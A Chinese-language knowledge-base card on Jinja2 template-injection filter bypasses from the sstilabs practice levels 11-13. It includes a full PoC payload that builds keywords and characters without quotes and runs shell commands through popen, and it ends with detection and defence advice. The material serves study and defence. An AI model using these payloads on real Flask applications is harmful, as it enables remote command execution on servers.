---
id: web-python-ssti-jinja2-self-string-charset-keyword-construction
title: Jinja2 SSTI 引号/加号/点号/中括号/下划线/数字/request 渐次封禁：dict|join 拼关键字 + self|string 索引取空格 + 过滤器字符串化字符集（sstilabs 11-13）
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-self-string-charset-construction
aliases:
- sstilabs Level 11
- sstilabs Level 12
- sstilabs Level 13
- self|string 取空格
- select|string 字符集
- dict|join 关键字拼接
- 无引号/空格字面量 SSTI
tags:
- jinja2
- ssti
- flask
- waf-bypass
- dict-join
- self-string
- charset-construction
- no-quotes
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V762
  verified_at: '2026-11-14T15:40:10+08:00'
  notes: 已对照原文与全部20图核对：Level11/12/13回显SSTILAB{enjoy_flask_ssti}（img17/19/20）、Level11 dict|join->__class__（img14）、select生成器字符串索引10空格（img16）与原文一致；本地Jinja2 3.1.2复核self|string=<TemplateReference None>长度24、索引18空格（原卡误写索引10/18均为空格，已改）、select生成器索引10空格/24下划线，dict(__cla=a,ss__=b)|join在a/b未定义时仍得__class__。已修正：空格字符本身未被WAF直接禁（因引号/+被禁需构造空格字面量）；Level13无数字黑名单且链走x.__init__.__globals__.__builtins__.__import__，不使用139；app.__doc__需上下文可见app。未验证点：未复跑sstilabs靶场。
---

## 一句话结论

当 Jinja2 SSTI 的 WAF 逐级封禁引号、加号、点号、中括号、下划线、数字与 `request` 时（空格字符本身未必被禁，但引号与 `+` 被禁后无法直接写出空格字面量），仍可用 `dict(未加引号的标识符=变量)|join` 拼出 `__class__` 等关键字，用 `self|string` 字符串按索引取出空格（固定布局第 18 位）与 `_`，并用 `{  }|select()|string`（生成器字符串）、`self|string|urlencode`、`app.__doc__|string` 等过滤器输出作为「字符集来源」按索引取字母/数字，从而在模板源码不出现任何被禁字符的情况下组装出完整的 `__subclasses__`→`popen` 链并执行命令。

## 原理

- **未加引号的字典键**：Jinja2 中 `dict(a=1,b=2)` 的键是 Python 标识符而不是字符串字面量；对字典做 `|join` 时迭代的是键，按键的书写顺序拼接。于是 `dict(__cla=a,ss__=b)|join` 得到 `__class__`，`dict(pop=a,en=b)|join` 得到 `popen`——源码里既不出现完整关键字，也不需要引号。变量 `a`、`b` 只是占位值，取任意已定义变量即可。
- **`self|string` 的自描述字符串**：模板中的 `self` 是 `TemplateReference` 对象，`|string` 后的 repr 在原文截图环境（Jinja2 3.1 实测一致）为 `<TemplateReference None>`，长度 24，索引 18 是空格（索引 10 是字符 `e`，不是空格）。用 `|attr('__getitem__')(18)`（或 `|attr('pop')(18)`）即可取到空格字符，用于拼接 `type flag` 一类带空格的命令。其他 Jinja2 版本的 repr 可能不同，按索引取字符前应先回显 `self|string` 确认偏移。
- **生成器字符串作为字符集**：`{  }|select()|string` 把空字典经 `select()` 过滤器得到的生成器转成字符串，形如 `<generator object select_or_reject at 0x0000024E14B8CAC0>`。这个字符串包含空格、`_`、字母和十六进制地址中的数字：固定布局下索引 10 是空格、索引 19-33 是 `select_or_reject` 片段（索引 24 为 `_`）。把它 `|list` 成字符列表后，用 `|attr('pop')(索引表达式)` 就能按位置取出任意需要的字符；索引本身由 `'ssss'|length*'ssssss'|length`（4×6=24）这类长度算术得到，不需要直接写数字（见 [[web-python-ssti-jinja2-length-arithmetic-number-construction]]）。
- **`urlencode` 补出 `%`**：`self|string|urlencode` 会把空格编码为 `%20`，从而在字符集中引入 `%`，供需要百分号格式化的场景使用；`app.__doc__|string`（Flask 应用类的 docstring）则是另一处稳定的长文本字符集来源。
- **`__getitem__`/`pop` 与 attr 组合**：黑名单禁掉点号和中括号时，`|attr('__getitem__')(key)` 等价于 `[key]`，`|attr('pop')(i)` 等价于取列表第 i 个元素；`|attr(变量)` 中变量本身可由 `dict|join` 拼出，因此整条链没有字面量属性名。
- **request 可用时缩短构造**：若 `request` 未被禁（sstilabs Level 12），可以把键名拆到 GET 参数里：`?z=__init__&zz=__globals__&zzz=__builtins__&zzzz=eval&zzzzz=eval载荷`，模板侧用 `request|attr('args')|attr('get')(键名表达式)` 取值。注意 `request.args` 是 dict-like，`request|attr('args')|attr('a')` 取不到 GET 参数 `a`，必须经 `.get()` 方法。
- **为什么成立**：WAF 做的是原始模板文本的字符/关键字匹配，而 Jinja2 在渲染期才求值；上述所有构造物（字典键、过滤器输出、按索引取字符）在源码层面都是允许字符，被禁字符只在渲染后的 Python 字符串里出现。

## 触发条件

- 目标存在 Jinja2/Flask SSTI，且 Jinja2 版本允许 `dict`、`join`、`attr`、`select`、`string`、`list`、`urlencode` 等基础过滤器与 `self` 变量。
- WAF 黑名单覆盖引号、加号、点、中括号、下划线、数字、`request` 等常见字符/关键字（或引号/+ 被禁导致无法写出空格字面量），但未对过滤器组合做语法级检测。
- 需要目标环境可执行命令（`os` 可达），且回显或带外通道可用。

## 利用步骤

1. 确认注入与可用过滤器：`{{7*7}}`、`{{self}}`、`{{ {  }|select()|string }}` 观察输出是否含预期字符串。
2. 用 `dict(...)|join` 构造固定词：`__class__`、`__base__`、`__subclasses__`、`__getitem__`、`__init__`、`__globals__`、`popen`、`read`。
3. 取空格与 `_`：`self|string` 按索引 18 取空格（先回显确认目标版本 repr 的偏移）；`{  }|select()|string|list` 按索引 24 取 `_`（原文截图环境实测：索引 10 为空格、索引 24 为 `_`）。
4. 拼命令：`(dict(type=abc)|join, 空格, dict(flag=b)|join)|join` 得到 `type flag`。
5. 组装链：`{{()|attr(class)|attr(base)|attr(subclasses)()|attr(getitem)(139)|attr(init)|attr(globals)|attr(getitem)(popen)(命令)|attr(read)()}}`。
6. Level 12 环境可用 `request.args.get` 承载各关键字与 eval 载荷，进一步缩短 payload；Level 13 环境把下划线、空格、数字全部改由长度乘法和字符集索引生成。

## PoC

sstilabs Level 11（引号、加号、request、点、中括号全禁；空格字符本身未被禁，但因引号/加号不可用，需由 `self|string` 构造空格）成功 payload 的骨架：

```jinja2
{%set a=dict(__cla=a,ss__=b)|join %}{# __class__ #}
{%set b=dict(__bas=a,e__=b)|join %}{# __base__ #}
{%set c=dict(__subcla=a,sses__=b)|join %}{# __subclasses__ #}
{%set d=dict(__ge=a,titem__=a)|join %}{# __getitem__ #}
{%set e=dict(__in=a,it__=b)|join %}{# __init__ #}
{%set f=dict(__glo=a,bals__=b)|join %}{# __globals__ #}
{%set g=dict(pop=a,en=b)|join %}{# popen #}
{%set h=self|string|attr(d)(18)%}{# 空格 #}
{%set i=(dict(type=abc)|join,h,dict(flag=b)|join)|join%}{# type flag #}
{%set j=dict(read=a)|join%}{# read #}
{{()|attr(a)|attr(b)|attr(c)()|attr(d)(139)|attr(e)|attr(f)|attr(d)(g)(i)|attr(j)()}}
```

Level 13 中 `_` 与空格改为字符集索引（`a={ }|select|string|list`，`c=a|attr('pop')(4*6)` 取 `_`，`cc=a|attr('pop')(2*5)` 取空格），关键字用 `(c,c,dict(get=a,item=a)|join,c,c)|join` 形式拼出，最终 `{{x|attr(...)...}}` 链经 `x.__init__.__globals__.__builtins__.__import__('os')` 执行 `type flag`；该关不设数字黑名单，也不需要 Level 9/11 的子类索引 139（`4*6`、`2*5` 只是沿用长度乘法取字符集索引）。

## 变体与关联

- **字符集来源变体**：`self|string`、`{  }|select()|string`、`app.__doc__|string`、`lipsum|string`（函数名中含 `_`）；`urlencode` 可补出 `%`，配合 `%c` 格式化构造任意串；`app.__doc__|string` 需上下文中可见 `app` 才可用。
- **关键字构造**：`dict(...)|join` 与 `~` 连接、相邻字符串字面量 `'cla''ss'`、`reverse`/`replace` 过滤器、`chr()` 拼接互为替代。
- **数字构造**：本场景的索引 139 依赖 `'aa...'|length` 乘加，详见 [[web-python-ssti-jinja2-length-arithmetic-number-construction]]。
- **关联**：[[web-python-ssti-jinja2-dict-join-keyword-construction]]（dict|join 的另一实战链，含 SSRF/余额溢出前置）、[[web-python-ssti-jinja2-percent-c-char-blacklist-bypass]]（字符完全受限时用 `%c` 元组重建目标串）、[[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]（\x5f/attr/request.args 基础绕过）。
- **边界**：`select()`、`urlencode`、`self` 等被禁用时需换字符集来源；不同 Jinja2 版本的 `self|string` repr 有差异，按索引取 `_` 前应先回显确认偏移。

## 检测与防御

- 检测：模板输入中出现 `dict(`、`|join`、`|attr`、`self|string`、`select(`、`urlencode` 等组合特征；同一参数高密度出现 `{%set%}` 与十六进制地址/生成器 repr 的响应内容（说明字符集推导在回显调试）。
- 防御：禁止 `render_template_string` 渲染用户输入；使用 `SandboxedEnvironment` 并移除 `self`、`select`、`urlencode` 等不必要全局/过滤器；黑名单升级为语法/词法分析 + 过滤器白名单，而非字符黑名单。
- 检测：模板响应泄露出 `generator object`、`TemplateReference` 等 repr 时告警，这通常意味着攻击者正在试探字符集。
